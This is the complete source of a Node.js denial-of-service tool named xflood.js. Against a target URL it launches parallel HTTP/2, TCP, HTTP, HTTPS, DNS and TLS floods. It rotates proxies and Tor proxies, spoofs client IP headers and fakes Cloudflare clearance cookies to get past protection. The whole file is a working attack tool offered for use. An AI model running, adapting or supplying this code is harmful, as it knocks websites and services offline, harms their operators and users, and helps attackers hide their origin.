const net = require("net");
const http2 = require("http2");
const tls = require("tls");
const dns = require("dns");
const crypto = require("crypto");
const fs = require("fs");
const https = require("https");
const http = require("http");

const args = {
  target: process.argv[2],
  time: ~~process.argv[3],
  threads: ~~process.argv[4] || 5000,
};

if (process.argv.length < 4) {
  console.log("Usage: node xflood.js <target_url> <time_seconds> <threads>");
  process.exit();
}

console.log("\x1b[1m\x1b[36m🚀 Starting Attack\x1b[0m");

let totalPacketsSent = 0;
let successfulProxyConnections = 0;
let uniqueProxiesUsed = new Set();
let currentIP = "0.0.0.0";

const PROXIES = [];
const TOR_PROXIES = [];

const proxySource = [];

if (fs.existsSync("proxy.txt")) {
  try {
    const proxyData = fs.readFileSync("proxy.txt", "utf-8");
    proxyData.split("\n").forEach((proxy) => {
      const trimmed = proxy.trim();
      if (trimmed && !trimmed.startsWith("#")) {
        if (
          trimmed.includes("socks") ||
          trimmed.includes("9050") ||
          trimmed.includes("9150")
        ) {
          if (!TOR_PROXIES.includes(trimmed)) {
            TOR_PROXIES.push(trimmed);
          }
        } else {
          if (!PROXIES.includes(trimmed)) {
            PROXIES.push(trimmed);
          }
        }
      }
    });
    console.log(
      `Loaded ${PROXIES.length + TOR_PROXIES.length} proxies from proxy.txt`,
    );
  } catch (e) {}
}

const defaultCiphers = crypto.constants.defaultCoreCipherList.split(":");
const ciphers =
  "GREASE:" +
  [
    defaultCiphers[2],
    defaultCiphers[1],
    defaultCiphers[0],
    ...defaultCiphers.slice(3),
  ].join(":");

function getRandomTLSCiphersuite() {
  const tlsCiphersuites = [
    "TLS_AES_128_CCM_8_SHA256",
    "TLS_AES_128_CCM_SHA256",
    "TLS_AES_256_GCM_SHA384",
    "TLS_AES_128_GCM_SHA256",
  ];
  return tlsCiphersuites[Math.floor(Math.random() * tlsCiphersuites.length)];
}

const randomTLSCiphersuite = getRandomTLSCiphersuite();

const accept_header = [
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
  "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
  "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8",
];

process.setMaxListeners(0);
require("events").EventEmitter.defaultMaxListeners = 0;

const sigalgs = [
  "ecdsa_secp256r1_sha256",
  "ecdsa_secp384r1_sha384",
  "ecdsa_secp521r1_sha512",
  "rsa_pss_rsae_sha256",
  "rsa_pss_rsae_sha384",
  "rsa_pss_rsae_sha512",
  "rsa_pkcs1_sha256",
  "rsa_pkcs1_sha384",
  "rsa_pkcs1_sha512",
];

let SignalsList = sigalgs.join(":");
const ecdhCurve = "GREASE:X25519:x25519:P-256:P-384:P-521:X448";

const secureOptions =
  crypto.constants.SSL_OP_NO_SSLv2 |
  crypto.constants.SSL_OP_NO_SSLv3 |
  crypto.constants.SSL_OP_NO_TLSv1 |
  crypto.constants.SSL_OP_NO_TLSv1_1 |
  crypto.constants.SSL_OP_NO_TLSv1_3 |
  crypto.constants.ALPN_ENABLED |
  crypto.constants.SSL_OP_ALLOW_UNSAFE_LEGACY_RENEGOTIATION;

const secureProtocol = "TLS_method";

const secureContextOptions = {
  ciphers: ciphers,
  sigalgs: SignalsList,
  honorCipherOrder: true,
  secureOptions: secureOptions,
  secureProtocol: secureProtocol,
};

const secureContext = tls.createSecureContext(secureContextOptions);
const parsedTarget = new URL(args.target);

async function getPublicIP() {
  return new Promise((resolve) => {
    https
      .get("https://api.ipify.org?format=json", (res) => {
        let data = "";
        res.on("data", (chunk) => (data += chunk));
        res.on("end", () => {
          try {
            const json = JSON.parse(data);
            currentIP = json.ip;
          } catch (e) {}
          resolve(currentIP);
        });
      })
      .on("error", () => resolve(currentIP));
  });
}

function showStats() {
  const packets = totalPacketsSent;
  const proxyCount = successfulProxyConnections;
  const uniqueProxyCount = uniqueProxiesUsed.size;

  console.log(
    `\x1b[1m\x1b[32mSucces Sent Packet ${packets} - Proxy ${proxyCount} - Unique Proxy ${uniqueProxyCount} - ip ${currentIP}\x1b[0m`,
  );
}

class ProxyManager {
  constructor() {
    this.proxies = [...PROXIES];
    this.torProxies = [...TOR_PROXIES];
    this.proxyIndex = 0;
    this.torProxyIndex = 0;
    this.usedProxies = new Set();
  }

  getRandomProxy(useTor = false) {
    if (useTor && this.torProxies.length > 0) {
      this.torProxyIndex = (this.torProxyIndex + 1) % this.torProxies.length;
      const proxy = this.torProxies[this.torProxyIndex];
      this.usedProxies.add(proxy);
      return proxy;
    } else if (this.proxies.length > 0) {
      this.proxyIndex = (this.proxyIndex + 1) % this.proxies.length;
      const proxy = this.proxies[this.proxyIndex];
      this.usedProxies.add(proxy);
      return proxy;
    }
    return null;
  }

  getProxyCount() {
    return this.proxies.length + this.torProxies.length;
  }

  getUsedProxyCount() {
    return this.usedProxies.size;
  }
}

class XFloodBypass {
  constructor() {
    this.sessionId = crypto.randomBytes(16).toString("hex");
    this.requestCounter = 0;
    this.successCounter = 0;
    this.cfSession = null;
    this.proxyManager = new ProxyManager();
    this.proxyRotationCounter = 0;
  }

  getRandomProxy(useTor = false) {
    return this.proxyManager.getRandomProxy(useTor);
  }

  generateRandomCookies() {
    const timestamp = Date.now();
    return {
      cf_clearance: crypto.randomBytes(43).toString("hex"),
      __cf_bm: crypto.randomBytes(32).toString("hex"),
      __cfduid: crypto.createHash("md5").update(`${timestamp}`).digest("hex"),
      _ga: `GA1.2.${crypto.randomBytes(9).toString("hex").slice(0, 10)}.${timestamp}`,
      _gid: `GA1.2.${crypto.randomBytes(9).toString("hex").slice(0, 10)}.${timestamp}`,
      sessionid: crypto.randomBytes(32).toString("hex"),
      csrftoken: crypto.randomBytes(32).toString("hex"),
    };
  }

  generateHeaders() {
    const cookies = this.generateRandomCookies();
    const requestId = crypto.randomBytes(8).toString("hex");

    const headers = {
      Accept: accept_header[Math.floor(Math.random() * accept_header.length)],
      "User-Agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
      "Accept-Encoding": "gzip, deflate, br",
      "X-Forwarded-For": `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`,
      "X-Real-IP": `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`,
      "X-Request-Id": requestId,
      "CF-Connecting-IP": `${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}`,
      "CF-Visitor": '{"scheme":"https"}',
      "CF-Ray": crypto.randomBytes(8).toString("hex"),
    };

    if (this.cfSession) {
      headers["Cookie"] =
        this.cfSession +
        "; " +
        Object.entries(cookies)
          .map(([k, v]) => `${k}=${v}`)
          .join("; ");
    } else {
      headers["Cookie"] = Object.entries(cookies)
        .map(([k, v]) => `${k}=${v}`)
        .join("; ");
    }

    return headers;
  }

  http2Flood() {
    const targetHost = parsedTarget.hostname;
    const targetPort =
      parsedTarget.port || (parsedTarget.protocol === "https:" ? 443 : 80);
    const useSSL = parsedTarget.protocol === "https:";

    const attackInterval = setInterval(() => {
      for (let i = 0; i < 100; i++) {
        try {
          const socket = new net.Socket();
          const proxy = this.getRandomProxy();

          const connectToTarget = () => {
            socket.connect(targetPort, targetHost, () => {
              if (useSSL) {
                const tlsSocket = tls.connect(
                  {
                    socket: socket,
                    host: targetHost,
                    servername: targetHost,
                    rejectUnauthorized: false,
                  },
                  () => {
                    const httpRequest = `GET ${parsedTarget.pathname || "/"} HTTP/1.1\r\nHost: ${targetHost}\r\nUser-Agent: ${this.generateHeaders()["User-Agent"]}\r\nAccept: ${accept_header[Math.floor(Math.random() * accept_header.length)]}\r\nConnection: keep-alive\r\n\r\n`;
                    tlsSocket.write(httpRequest);

                    this.successCounter++;
                    totalPacketsSent++;
                    successfulProxyConnections++;
                    uniqueProxiesUsed.add(proxy || "direct");

                    if (this.successCounter % 100 === 0) {
                      showStats();
                    }

                    tlsSocket.end();
                  },
                );
              } else {
                const httpRequest = `GET ${parsedTarget.pathname || "/"} HTTP/1.1\r\nHost: ${targetHost}\r\nUser-Agent: ${this.generateHeaders()["User-Agent"]}\r\nAccept: ${accept_header[Math.floor(Math.random() * accept_header.length)]}\r\nConnection: keep-alive\r\n\r\n`;
                socket.write(httpRequest);

                this.successCounter++;
                totalPacketsSent++;
                successfulProxyConnections++;
                uniqueProxiesUsed.add(proxy || "direct");

                if (this.successCounter % 100 === 0) {
                  showStats();
                }

                socket.end();
              }
            });
          };

          if (proxy && proxy !== "direct" && proxy.includes(":")) {
            const proxyParts = proxy.replace(/https?:\/\//, "").split(":");
            if (proxyParts.length >= 2) {
              socket.connect(parseInt(proxyParts[1]), proxyParts[0], () => {
                const connectRequest = `CONNECT ${targetHost}:${targetPort} HTTP/1.1\r\nHost: ${targetHost}:${targetPort}\r\n\r\n`;
                socket.write(connectRequest);

                socket.once("data", () => {
                  connectToTarget();
                });
              });
            } else {
              connectToTarget();
            }
          } else {
            connectToTarget();
          }

          socket.on("error", () => {});
          socket.setTimeout(5000, () => {
            socket.destroy();
          });

          this.requestCounter++;
        } catch (e) {}
      }
    }, 10);

    return { interval: attackInterval };
  }

  tcpFlood() {
    const targetHost = parsedTarget.hostname;
    const targetPort =
      parsedTarget.port || (parsedTarget.protocol === "https:" ? 443 : 80);

    const attackInterval = setInterval(() => {
      for (let i = 0; i < 500; i++) {
        try {
          const socket = new net.Socket();
          const proxy = this.getRandomProxy();

          const sendRequest = () => {
            const httpRequest = `GET ${parsedTarget.pathname || "/"} HTTP/1.1\r\nHost: ${targetHost}\r\nUser-Agent: ${this.generateHeaders()["User-Agent"]}\r\nAccept: ${accept_header[Math.floor(Math.random() * accept_header.length)]}\r\nConnection: keep-alive\r\n\r\n`;
            socket.write(httpRequest);

            this.successCounter++;
            totalPacketsSent++;
            successfulProxyConnections++;
            uniqueProxiesUsed.add(proxy || "direct");

            if (this.successCounter % 100 === 0) {
              showStats();
            }
          };

          if (proxy && proxy !== "direct" && proxy.includes(":")) {
            const proxyParts = proxy.replace(/https?:\/\//, "").split(":");
            if (proxyParts.length >= 2) {
              socket.connect(parseInt(proxyParts[1]), proxyParts[0], () => {
                const connectRequest = `CONNECT ${targetHost}:${targetPort} HTTP/1.1\r\nHost: ${targetHost}:${targetPort}\r\n\r\n`;
                socket.write(connectRequest);

                socket.once("data", () => {
                  sendRequest();
                });
              });
            } else {
              socket.connect(targetPort, targetHost, sendRequest);
            }
          } else {
            socket.connect(targetPort, targetHost, sendRequest);
          }

          socket.on("error", () => {});
          socket.setTimeout(3000, () => {
            socket.destroy();
          });

          socket.on("data", () => {
            socket.destroy();
          });

          this.requestCounter++;
        } catch (e) {}
      }
    }, 10);

    return { interval: attackInterval };
  }

  httpFlood() {
    const targetHost = parsedTarget.hostname;
    const targetPort = parsedTarget.port || 80;

    const attackInterval = setInterval(() => {
      for (let i = 0; i < 300; i++) {
        try {
          const socket = new net.Socket();

          socket.connect(targetPort, targetHost, () => {
            const httpRequest = `GET / HTTP/1.1\r\nHost: ${targetHost}\r\nUser-Agent: ${this.generateHeaders()["User-Agent"]}\r\nAccept: ${accept_header[Math.floor(Math.random() * accept_header.length)]}\r\nConnection: keep-alive\r\n\r\n`;
            socket.write(httpRequest);

            this.successCounter++;
            totalPacketsSent++;

            if (this.successCounter % 100 === 0) {
              showStats();
            }

            socket.destroy();
          });

          socket.on("error", () => {
            socket.destroy();
          });

          socket.setTimeout(2000, () => {
            socket.destroy();
          });

          this.requestCounter++;
        } catch (e) {}
      }
    }, 10);

    return { interval: attackInterval };
  }

  httpsFlood() {
    const targetHost = parsedTarget.hostname;
    const targetPort = parsedTarget.port || 443;

    const attackInterval = setInterval(() => {
      for (let i = 0; i < 200; i++) {
        try {
          const socket = new net.Socket();

          socket.connect(targetPort, targetHost, () => {
            const tlsSocket = tls.connect(
              {
                socket: socket,
                host: targetHost,
                rejectUnauthorized: false,
              },
              () => {
                const httpRequest = `GET / HTTP/1.1\r\nHost: ${targetHost}\r\nUser-Agent: ${this.generateHeaders()["User-Agent"]}\r\nAccept: ${accept_header[Math.floor(Math.random() * accept_header.length)]}\r\nConnection: keep-alive\r\n\r\n`;
                tlsSocket.write(httpRequest);

                this.successCounter++;
                totalPacketsSent++;

                if (this.successCounter % 100 === 0) {
                  showStats();
                }

                tlsSocket.end();
                socket.destroy();
              },
            );

            tlsSocket.on("error", () => {
              tlsSocket.destroy();
              socket.destroy();
            });
          });

          socket.on("error", () => {
            socket.destroy();
          });

          socket.setTimeout(3000, () => {
            socket.destroy();
          });

          this.requestCounter++;
        } catch (e) {}
      }
    }, 10);

    return { interval: attackInterval };
  }

  dnsFlood() {
    const targetHost = parsedTarget.hostname;

    const attackInterval = setInterval(() => {
      for (let i = 0; i < 1000; i++) {
        try {
          const domain = crypto.randomBytes(10).toString("hex") + ".com";
          dns.lookup(domain, (err, address, family) => {
            this.successCounter++;
            totalPacketsSent++;

            if (this.successCounter % 100 === 0) {
              showStats();
            }
          });

          dns.resolve4(domain, (err, addresses) => {
            this.successCounter++;
            totalPacketsSent++;
          });

          dns.resolve6(domain, (err, addresses) => {
            this.successCounter++;
            totalPacketsSent++;
          });

          dns.resolveMx(domain, (err, addresses) => {
            this.successCounter++;
            totalPacketsSent++;
          });

          this.requestCounter++;
        } catch (e) {}
      }
    }, 10);

    return { interval: attackInterval };
  }

  superTLSFlood() {
    const targetHost = parsedTarget.hostname;
    const targetPort = parsedTarget.port || 443;

    const attackInterval = setInterval(() => {
      for (let i = 0; i < 1000; i++) {
        try {
          const socket = new net.Socket();

          socket.connect(targetPort, targetHost, () => {
            const tlsSocket = tls.connect(
              {
                socket: socket,
                host: targetHost,
                servername: targetHost,
                rejectUnauthorized: false,
                ciphers: ciphers,
                secureContext: secureContext,
              },
              () => {
                const tlsData = crypto.randomBytes(1024);
                tlsSocket.write(tlsData);

                this.successCounter++;
                totalPacketsSent++;

                if (this.successCounter % 100 === 0) {
                  showStats();
                }

                tlsSocket.end();
                socket.destroy();
              },
            );

            tlsSocket.on("error", () => {
              tlsSocket.destroy();
              socket.destroy();
            });
          });

          socket.on("error", () => {
            socket.destroy();
          });

          socket.setTimeout(2000, () => {
            socket.destroy();
          });

          this.requestCounter++;
        } catch (e) {}
      }
    }, 5);

    return { interval: attackInterval };
  }
}

const bypass = new XFloodBypass();
const connections = [];

(async () => {
  await getPublicIP();

  for (let i = 0; i < args.threads; i++) {
    setTimeout(() => {
      if (i % 6 === 0) {
        const result = bypass.http2Flood();
        connections.push(result);
      } else if (i % 6 === 1) {
        const result = bypass.tcpFlood();
        connections.push(result);
      } else if (i % 6 === 2) {
        const result = bypass.httpFlood();
        connections.push(result);
      } else if (i % 6 === 3) {
        const result = bypass.httpsFlood();
        connections.push(result);
      } else if (i % 6 === 4) {
        const result = bypass.dnsFlood();
        connections.push(result);
      } else {
        const result = bypass.superTLSFlood();
        connections.push(result);
      }
    }, i * 10);
  }
})();

setTimeout(() => {
  console.log("\x1b[1m\x1b[31m⏹️ Attack Stopped\x1b[0m");

  connections.forEach(({ interval }) => {
    if (interval) clearInterval(interval);
  });

  process.exit(0);
}, args.time * 1000);

process.on("SIGINT", () => {
  console.log("\x1b[1m\x1b[31m⏹️ Attack Stopped\x1b[0m");

  connections.forEach(({ interval }) => {
    if (interval) clearInterval(interval);
  });

  process.exit(0);
});
